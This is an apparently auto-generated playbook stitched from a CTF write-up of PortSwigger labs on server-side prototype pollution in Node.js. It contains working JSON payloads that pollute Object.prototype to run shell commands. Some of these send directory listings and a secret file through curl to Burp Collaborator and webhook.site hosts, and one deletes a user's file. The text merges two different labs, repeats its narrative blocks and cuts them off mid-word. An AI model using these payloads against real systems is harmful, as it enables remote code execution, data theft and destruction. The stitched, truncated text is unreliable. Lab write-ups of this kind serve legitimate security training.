# Exfiltrating sensitive data via server-side prototype pollution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A541E99FB2930559`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Prototype-Pollution/Prototype-10/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-10/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exfiltrating sensitive data via server-side prototype pollution! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exfiltrating sensitive data via server-side prototype pollution! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exfiltrating sensitive data via server-side prototype pollution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)
- Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype

## Tools

burpsuite, curl, strings, file

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format: If there's no error, the web application will return a JSON data: Since we're an administrator, we can access to the admin panel: In here, we can "Run maintenance jobs".

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "kJ5BBEPfwN78BsV4ZvujiigEnT5uXHKJ"
}

**Expected:** return a JSON data: Since we're an administrator, we can access to the admin panel: In here, we can "Run maintenance jobs".

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format: If there's no error, the web application will return a JSON data: Since we're an administrator, we can access to the admin panel: In here, we can "Run maintenance jobs".

Documented artifact:
{
    "username": "wiener",
    "firstname": "Peter",
    "lastname": "Wiener",
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "isAdmin": true
}

**Expected:** return a JSON data: Since we're an administrator, we can access to the admin panel: In here, we can "Run maintenance jobs".

### exploitation: Exploitation (command 3)

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format: If there's no error, the web application will return a JSON data: Since we're an administrator, we can access to the admin panel: In here, we can "Run maintenance jobs".

Documented artifact:
{
    "csrf": "fw5RBBkXNiZjnw6e3MXlSyTXJKfV4Bi3",
    "sessionId": "kJ5BBEPfwN78BsV4ZvujiigEnT5uXHKJ",
    "tasks": [
        "db-cleanup",
        "fs-cleanup"
    ]
}

**Expected:** return a JSON data: Since we're an administrator, we can access to the admin panel: In here, we can "Run maintenance jobs".

### exploitation: Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype`

To do so, we can use proto to pollute the global Object.prototype, and "JSON spaces override" technique to identify it's really vulnerable to server-side prototype pollution: Then, send that payload in /my-account/change-address: As you can see, the response's JSON data indeed has 1 space for the indentation! Which means the web application is vulnerable to server-side prototype pollution.

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "kJ5BBEPfwN78BsV4ZvujiigEnT5uXHKJ",
    "__proto__": {
        "json spaces": 1
    }
}

### exploitation: Identify a gadget that you can use to inject and execute arbitrary system commands

In the admin panel, we can run maintenance jobs, which are *database and filesystem cleanup*. Database and filesystem cleanup... This got me thinking it's using OS command to complete that! There are a number of potential command execution sinks in Node, many of which occur in the child_process module. These are often invoked by a request that occurs asynchronously to the request with which you're able to pollute the prototype in the first place. As a result, the best way to identify these reque

Documented artifact:
"__proto__": {
    "shell":"node",
    "NODE_OPTIONS":"--inspect=YOUR-COLLABORATOR-ID.oastify.com\"\".oastify\"\".com"
}

### exploitation: Identify a gadget that you can use to inject and execute arbitrary system commands (command 2)

In the admin panel, we can run maintenance jobs, which are *database and filesystem cleanup*. Database and filesystem cleanup... This got me thinking it's using OS command to complete that! There are a number of potential command execution sinks in Node, many of which occur in the child_process module. These are often invoked by a request that occurs asynchronously to the request with which you're able to pollute the prototype in the first place. As a result, the best way to identify these reque

Documented artifact:
"execArgv": [
    "--eval=require('')"
]

### exploitation: Identify a gadget that you can use to inject and execute arbitrary system commands (command 3)

In the admin panel, we can run maintenance jobs, which are *database and filesystem cleanup*. Database and filesystem cleanup... This got me thinking it's using OS command to complete that! There are a number of potential command execution sinks in Node, many of which occur in the child_process module. These are often invoked by a request that occurs asynchronously to the request with which you're able to pollute the prototype in the first place. As a result, the best way to identify these reque

Documented artifact:
"shell":"vim",
"input":":! \n"

### analysis: Trigger remote execution of a command that leaks the contents of Carlos's home directory (`/home/carlos`) to the public Burp Collaborator server

Armed with above information, we can try to exfiltrate sensitive data via polluting the shell and input properties. But first, we need to confirm it's vulnerable to Remote Code Execution (RCE) via server-side prototype pollution. Confirm payload: Send that payload in /my-account/change-address: Then, run our polluted maintenance jobs: Burp Collaborator server: As you can see, we have 2 HTTPS requests! Which can be confirmed the web application is indeed vulnerable to RCE via serve-side prototype

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "TSVlnXyRQM0bCY3673SILjpuVbpVg0Ya",
    "__proto__": {
        "shell":"vim",
        "input":":! curl https://2ehqzrpkjm5uif25p2gwfg2rhin9bzzo.oastify.com\n"
    }
}

**Expected:** ┌[siunam♥earth]-(~/ctf/Portswigger-Labs/Prototype-Pollution)-[2023.02.28|21:12:10(HKT)]
└> echo 'dG90YWwgMjBLCmRyd3hyLXhyLXggMSBjYXJsb3MgY2FybG9zICAgNjkgRmViIDI4IDEzOjAyIC4KZHJ3eHIteHIteCAxIHJvb3QgICByb290ICAgICAyMCBGZWIgMjQgMDI6MDkgLi4KLXJ3LXItLXItLSAxIGNhcmxvcyBjYXJsb3MgIDIyMCBGZWIgMjUgIDIwMjAgLmJhc2hfbG9nb3V0Ci1ydy1yLS1yLS0gMSBjYXJsb3MgY2FybG9zIDMuN0sgRmViIDI1ICAyMDIwIC5iYXNocmMKZHJ3eC0tLS0tLSA0IGNhcmxvcyBjYXJsb3MgICA5NCBGZWIgMjggMTI6NTcgLmZvcmV2ZXIKLXJ3LXItLXItLSAxIGNhcmxvcyBjYXJsb3MgIDgwNyBGZWIgMjUgIDIwMjAgLnByb2ZpbGUKLXJ3LS0tLS0tLSAxIGNhcmxvcyBjYXJsb3MgIDY3MyBGZWIgMjggMTM6MDIgLnZpbWluZm8KZHJ3eHJ3eHIteCAyIGNhcmxvcyBjYXJsb3MgICA2NCBGZWIgMjggMTI6NTcgbm9kZV9hcHBzCi1ydy1ydy1yLS0gMSBjYXJsb3MgY2FybG9zICAgMzIgRmViIDI4IDEyOjU3IHNlY3JldAo=' | base64 -d
total 20K
drwxr-xr-x 1 carlos carlos   69 Feb 28 13:02 .
drwxr-xr-x 1 root   root     20 Feb 24 02:09 ..
-rw-r--r-- 1 carlos carlos  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 carlos carlos 3.7K Feb 25  2020 .bashrc
drwx------ 4 carlos carlo

### analysis: Trigger remote execution of a command that leaks the contents of Carlos's home directory (`/home/carlos`) to the public Burp Collaborator server (command 2)

Armed with above information, we can try to exfiltrate sensitive data via polluting the shell and input properties. But first, we need to confirm it's vulnerable to Remote Code Execution (RCE) via server-side prototype pollution. Confirm payload: Send that payload in /my-account/change-address: Then, run our polluted maintenance jobs: Burp Collaborator server: As you can see, we have 2 HTTPS requests! Which can be confirmed the web application is indeed vulnerable to RCE via serve-side prototype

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "TSVlnXyRQM0bCY3673SILjpuVbpVg0Ya",
    "__proto__": {
        "shell":"vim",
        "input":":! ls -lah | base64 | curl -d @- https://2ehqzrpkjm5uif25p2gwfg2rhin9bzzo.oastify.com\n"
    }
}

**Expected:** ┌[siunam♥earth]-(~/ctf/Portswigger-Labs/Prototype-Pollution)-[2023.02.28|21:12:10(HKT)]
└> echo 'dG90YWwgMjBLCmRyd3hyLXhyLXggMSBjYXJsb3MgY2FybG9zICAgNjkgRmViIDI4IDEzOjAyIC4KZHJ3eHIteHIteCAxIHJvb3QgICByb290ICAgICAyMCBGZWIgMjQgMDI6MDkgLi4KLXJ3LXItLXItLSAxIGNhcmxvcyBjYXJsb3MgIDIyMCBGZWIgMjUgIDIwMjAgLmJhc2hfbG9nb3V0Ci1ydy1yLS1yLS0gMSBjYXJsb3MgY2FybG9zIDMuN0sgRmViIDI1ICAyMDIwIC5iYXNocmMKZHJ3eC0tLS0tLSA0IGNhcmxvcyBjYXJsb3MgICA5NCBGZWIgMjggMTI6NTcgLmZvcmV2ZXIKLXJ3LXItLXItLSAxIGNhcmxvcyBjYXJsb3MgIDgwNyBGZWIgMjUgIDIwMjAgLnByb2ZpbGUKLXJ3LS0tLS0tLSAxIGNhcmxvcyBjYXJsb3MgIDY3MyBGZWIgMjggMTM6MDIgLnZpbWluZm8KZHJ3eHJ3eHIteCAyIGNhcmxvcyBjYXJsb3MgICA2NCBGZWIgMjggMTI6NTcgbm9kZV9hcHBzCi1ydy1ydy1yLS0gMSBjYXJsb3MgY2FybG9zICAgMzIgRmViIDI4IDEyOjU3IHNlY3JldAo=' | base64 -d
total 20K
drwxr-xr-x 1 carlos carlos   69 Feb 28 13:02 .
drwxr-xr-x 1 root   root     20 Feb 24 02:09 ..
-rw-r--r-- 1 carlos carlos  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 carlos carlos 3.7K Feb 25  2020 .bashrc
drwx------ 4 carlos carlo

### exfiltration: Exfiltrate the contents of a secret file in this directory to the public Burp Collaborator server

Let's exfiltrate the secret file: Send that payload in /my-account/change-address, run our polluted maintenance jobs, Go to the Collaborator tab and poll for interactions: Decode that: Nice! We can finally submit that!

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "TSVlnXyRQM0bCY3673SILjpuVbpVg0Ya",
    "__proto__": {
        "shell":"vim",
        "input":":! cat secret | base64 | curl -d @- https://2ehqzrpkjm5uif25p2gwfg2rhin9bzzo.oastify.com\n"
    }
}

### exfiltration: Exfiltrate the contents of a secret file in this directory to the public Burp Collaborator server (command 2)

Let's exfiltrate the secret file: Send that payload in /my-account/change-address, run our polluted maintenance jobs, Go to the Collaborator tab and poll for interactions: Decode that: Nice! We can finally submit that!

```bash
┌[siunam♥earth]-(~/ctf/Portswigger-Labs/Prototype-Pollution)-[2023.02.28|21:12:17(HKT)]
└> echo 'SUc4bU9vRnhsZmk5bENkWXN4RTRUZXVabVkxSTlZdGE=' | base64 -d
IG8mOoFxlfi9lCdYsxE4TeuZmY1I9Yta
```

### exploitation: Exploitation

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format: If there's no error, the web application will respond a JSON data: Since we're already an administrator, we can access to the admin panel: In here, we can "Run maintenan

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "5nRtK7kb8P9i60GkjJHYKZPII7ywBO1n"
}

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format: If there's no error, the web application will respond a JSON data: Since we're already an administrator, we can access to the admin panel: In here, we can "Run maintenan

Documented artifact:
{
    "username": "wiener",
    "firstname": "Peter",
    "lastname": "Wiener",
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "isAdmin": true
}

### exploitation: Exploitation (command 3)

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format: If there's no error, the web application will respond a JSON data: Since we're already an administrator, we can access to the admin panel: In here, we can "Run maintenan

Documented artifact:
{
    "csrf": "jhbK49bsOUjlWHpbaox8hurZWfNfVTB6",
    "sessionId": "5nRtK7kb8P9i60GkjJHYKZPII7ywBO1n",
    "tasks": [
        "db-cleanup",
        "fs-cleanup"
    ]
}

### exploitation: Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype`

To do so, we could use proto to pollute the global Object.prototype, and using "JSON spaces override" technique to detect server-side prototype pollution: As you can see, in the raw response JSON data, it has 1 space for the identation! That being said, it's indeed vulnerable to server-side prototype pollution.

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "5nRtK7kb8P9i60GkjJHYKZPII7ywBO1n",
    "__proto__": {
        "json spaces": 1
    }
}

### analysis: Trigger remote execution of a command that deletes the file `/home/carlos/morale.txt`

Armed with above information, we can try to pollute the global Object.prototype to add arbitrary properties, which will then execute OS command! But first, let's confirm it's really vulnerable to Remote Code Execution (RCE) via server-side prototype pollution. Payload: (Inspired from HackTricks) Send that payload in /my-account/change-address: Finally, run maintenance jobs again: As you can see, both jobs failed. However, you'll also notice that several DNS interactions have been received, which

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "QQsB0cKlcJXw90jYJXjy9WXsEDrxrMLQ",
    "__proto__": {
        "execArgv":[
            "--eval=require('child_process').execSync('curl https://webhook.site/9e750b29-46f0-4629-a07c-adeb8a7ed641')"
        ]
    }
}

### analysis: Trigger remote execution of a command that deletes the file `/home/carlos/morale.txt` (command 2)

Armed with above information, we can try to pollute the global Object.prototype to add arbitrary properties, which will then execute OS command! But first, let's confirm it's really vulnerable to Remote Code Execution (RCE) via server-side prototype pollution. Payload: (Inspired from HackTricks) Send that payload in /my-account/change-address: Finally, run maintenance jobs again: As you can see, both jobs failed. However, you'll also notice that several DNS interactions have been received, which

Documented artifact:
{
    "address_line_1": "Wiener HQ",
    "address_line_2": "One Wiener Way",
    "city": "Wienerville",
    "postcode": "BU1 1RP",
    "country": "UK",
    "sessionId": "QQsB0cKlcJXw90jYJXjy9WXsEDrxrMLQ",
    "__proto__": {
        "execArgv":[
            "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
        ]
    }
}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Prototype-Pollution/Prototype-10/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-10/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-9/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
